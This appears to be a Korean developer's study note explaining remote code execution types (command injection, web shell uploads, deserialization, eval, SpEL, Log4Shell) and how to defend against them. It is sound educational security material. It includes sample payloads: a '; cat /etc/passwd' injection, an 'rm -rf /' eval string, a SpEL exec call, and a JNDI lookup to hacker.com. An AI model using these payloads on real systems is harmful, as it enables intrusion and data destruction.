---
title: 원격코드실행(RCE, Remote Code Execution)
date: 2026-12-10
order:
series:
tags:
  - 보안
summary: 해커가 내 서버에 명령을 내려서, 서버가 그 명령을 실행하게 만드는 취약점
draft: false
---
### 사용자의 입력이 코드/명령어로 실행이 되는 경우
=> 데이터로 취급해야할 사용자의 입력이 명령으로 해석이 되는 순간 RCE가 생긴다

**왜 가장 위험할까?** 서버를 통째로 장악당할 수 있습니다. DB 탈취, 파일 삭제, 악성코드 설치 등 뭐든 가능해서 보안 취약점 중 **최상위 위험**으로 분류됩니다. (Log4Shell이 대표적인 RCE 사고입니다.)

**방어법**
- 사용자 입력을 절대 그대로 실행하지 않기 (입력값 검증)
- 라이브러리·프레임워크를 최신 버전으로 유지하기 (보안 패치)
- 서버 프로세스 권한을 최소화하기 (뚫려도 피해를 제한)

### 실제 자주 나오는 상황
#### 1. **운영체제 명령어에 입력값을 이어 붙일 때 (명령어 인젝션)**
가장 전형적인 경우. 서버가 쉘 명령어를 실행하는데, 사용자 입력을 문자열로 이어 붙임
**예: "핑 테스트" 기능**
```java 
// 사용자가 IP를 입력하면 ping을 실행해주는 관리자 기능
String ip = request.getParameter("ip");
Runtime.getRuntime().exec("sh -c ping -c 1 " + ip);
```

정상 입력: `8.8.8.8`  
→ 실행되는 명령: `ping -c 1 8.8.8.8` ✅

악성 입력: `8.8.8.8; cat /etc/passwd`  
→ 실행되는 명령: `ping -c 1 8.8.8.8; cat /etc/passwd`

쉘에서 `;`, `&&`, `|`, `` ` ``, `$()` 는 "명령어 구분자"입니다. 그래서 ping 뒤에 해커의 명령이 **이어서 실행** 

**실제로 이런 기능이 많은 곳:** 이미지 변환(ImageMagick 호출), PDF 생성, 파일 압축/해제, 네트워크 진단 도구, 백업 스크립트 호출

---

#### 2. 파일 업로드를 검사하지 않을 때
사용자가 올린 파일을 서버가 그대로 저장하고, 실행 가능한 위치에 두는 경우
	예) 프로필 이미지 업로드
	
해커가 shell.jsp 파일을 업로드 (확장자 검사 없음)
→ 서버가 /uploads/shell.jsp 로 저장
→ 해커가 https://site.com/uploads/shell.jsp 에 접속
→ 서버가 그 파일을 "웹 페이지"로 실행해버림

`shell.jsp` 안에는 "서버에서 아무 명령이나 실행해주는 코드(웹쉘)"가 들어 있습니다. 이러면 해커는 브라우저로 서버를 원격 조종

**방어 포인트:** 확장자·MIME 타입 검증, 업로드 폴더에서 실행 권한 제거, 파일명을 서버가 새로 생성, 가능하면 S3 같은 별도 저장소 사용

---
#### 3. 역직렬화(Deserialization)를 그대로 믿을 때

조금 어렵지만 실제 사고가 매우 많은 유형이다.

**직렬화**는 객체를 바이트/문자열로 바꿔서 저장·전송하는 것이고, **역직렬화**는 그걸 다시 객체로 복원하는 것입니다. 문제는 복원 과정에서 객체 안의 코드가 **자동으로 실행될 수 있다**는 점입니다.

```java
// 클라이언트가 보낸 데이터를 그대로 객체로 복원
ObjectInputStream in = new ObjectInputStream(request.getInputStream());
Object obj = in.readObject();   // 이 순간 해커가 심어둔 코드가 실행될 수 있음
```

**비유:** 택배로 "조립식 가구"가 왔는데, 조립(복원)하는 순간 안에 숨겨둔 장치가 작동하는 상황입니다. 상자를 열어서 내용물을 확인하기 전에 이미 터진 것이죠.

Java의 `ObjectInputStream`, Python의 `pickle`, PHP의 `unserialize` 등에서 자주 발생합니다.

---

### 4. 입력값을 "코드"로 평가(eval)하는 기능을 쓸 때

언어가 제공하는 "문자열을 코드로 실행하는 기능"에 사용자 입력이 들어가는 경우입니다.

```java
// 계산기 기능을 편하게 만들려고 eval 사용
const result = eval(req.body.expression);
// expression = "require('child_process').execSync('rm -rf /')"
```


---

### 5. 템플릿 엔진·표현식 언어에 입력을 넣을 때 (SSTI, SpEL 인젝션)

Spring 프로젝트에서는 특히 알아둘 만한 유형입니다.

```java
// 사용자 입력을 SpEL(Spring 표현식)로 파싱
ExpressionParser parser = new SpelExpressionParser();
parser.parseExpression(userInput).getValue();
// userInput = "T(java.lang.Runtime).getRuntime().exec('calc')"
```

표현식 언어는 "값 계산"용인데 **자바 클래스를 직접 호출하는 기능**까지 있어서, 입력이 통제되지 않으면 곧바로 명령 실행으로 이어집니다. 과거 Spring4Shell 취약점도 이 계열입니다.

---

### 6. 라이브러리 자체의 취약점 (내가 코드를 안 짜도 생김)

내 코드가 아무 문제가 없어도, **사용하는 라이브러리가 입력을 위험하게 처리**하면 RCE가 됩니다. 앞서 말한 **Log4Shell**이 대표 사례입니다.

사용자가 보낸 값: ${jndi:ldap://hacker.com/evil}
서버가 이 값을 로그로 남김: log.info("User-Agent: " + userAgent)
→ Log4j가 "${...}" 를 특별한 명령으로 해석
→ hacker.com 에서 악성 코드를 내려받아 실행

**"로그 한 줄 남겼을 뿐인데 서버가 털린"** 사건이라 충격이 컸습니다. 그래서 의존성 업데이트와 취약점 점검(Dependabot, Snyk 등)이 중요합니다.

---

### 한눈에 정리

| 유형        | 위험한 상황                | 한 줄 방어법               |
| --------- | --------------------- | --------------------- |
| 명령어 인젝션   | 입력값을 쉘 명령어 문자열에 이어 붙임 | 쉘을 거치지 않고 인자 배열로 전달   |
| 파일 업로드    | 올린 파일이 실행 가능한 위치에 저장됨 | 확장자 검증 + 실행 권한 제거     |
| 역직렬화      | 외부 데이터를 객체로 그대로 복원    | 신뢰할 수 없는 데이터는 역직렬화 금지 |
| eval 계열   | 문자열을 코드로 실행하는 기능 사용   | eval 사용 금지            |
| 표현식/템플릿   | 입력이 SpEL·템플릿으로 해석됨    | 입력을 표현식에 넣지 않기        |
| 라이브러리 취약점 | 쓰는 라이브러리에 버그가 있음      | 지속적 업데이트 + 취약점 스캔     |

---
명령어 인젝션의 경우, 입력값을 명령어 문자열에 섞지 말고 인자로 따로 전달

```java
// ❌ 위험: 문자열을 이어 붙임 → 쉘이 전체를 명령으로 해석
Runtime.getRuntime().exec("sh -c ping -c 1 " + ip);

// ✅ 안전: 명령어와 인자를 분리 → ip는 그냥 "값"으로만 취급됨
new ProcessBuilder("ping", "-c", "1", ip).start();
// ip = "8.8.8.8; cat /etc/passwd" 를 넣어도 ping에 넘어가는 이상한 주소일 뿐
```

💡 SQL 인젝션의 해결책인 `PreparedStatement`(쿼리와 값을 분리)와 **같은 원리**
"명령과 데이터를 섞지 않는다"가 인젝션 계열 공격의 공통 방어 원칙이다.


*SQL 인젝션*
코드 인젝션의 한 기법으로 클라이언트의 입력값을 조작하여 악의적인 SQL 구문을 삽입해 데이터베이스를 비정상적으로 조작

예를들어, 입력값을 SQL 문자열에 직접 붙이면 위험
```java
String sql = "SELECT * FROM users WHERE name = '" + name + "'";
```

대신에 
```java
String sql = "SELECT * FROM users WHERE name = ?";
PreparedStatement ps = connection.prepareStatement(sql);
ps.setString(1, name);
```

setString이 실제 값을 넣는 파라미터 바인딩이다. 사용자가 SQL 문법처럼 보이는 값을 입력해도, 데이터베이스는 문자열 값으로 읽음

